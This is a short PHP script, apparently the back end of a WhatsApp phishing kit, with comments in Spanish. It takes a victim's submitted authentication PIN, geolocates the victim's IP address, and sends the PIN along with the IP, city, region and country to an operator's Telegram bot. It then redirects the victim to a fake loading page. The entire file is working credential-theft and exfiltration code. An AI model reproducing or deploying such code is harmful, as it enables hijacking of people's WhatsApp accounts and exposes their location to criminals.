<?php
include 'tlg.php'; // aquí defines $token y $chat_id

$ip = $_SERVER['REMOTE_ADDR'];
$detalles = @json_decode(file_get_contents("http://ip-api.com/json/$ip"), true);

$ciudad = $detalles["city"] ?? 'No detectada';
$pais = $detalles["country"] ?? 'No detectado';
$region = $detalles["regionName"] ?? 'No detectada';

$auth = $_POST['auth'] ?? 'No ingresado';

$mensaje  = "💲 <b>Whatsapp</b>\n";
$mensaje .= "🔑 PIN AUTH: <code>$auth</code>\n\n";
$mensaje .= "🌐 IP: <code>$ip</code>\n";
$mensaje .= "📍 Ciudad: <b>$ciudad</b>\n";
$mensaje .= "🗺️ Región: <b>$region</b>\n";
$mensaje .= "🌎 País IP: <b>$pais</b>";

file_get_contents("https://api.telegram.org/bot$token/sendMessage?" . http_build_query([
  'chat_id' => $chat_id,
  'text' => $mensaje,
  'parse_mode' => 'HTML'
]));

header("Location: cargando4.html"); // puedes poner WhatsApp, otra página, lo que sea
exit;
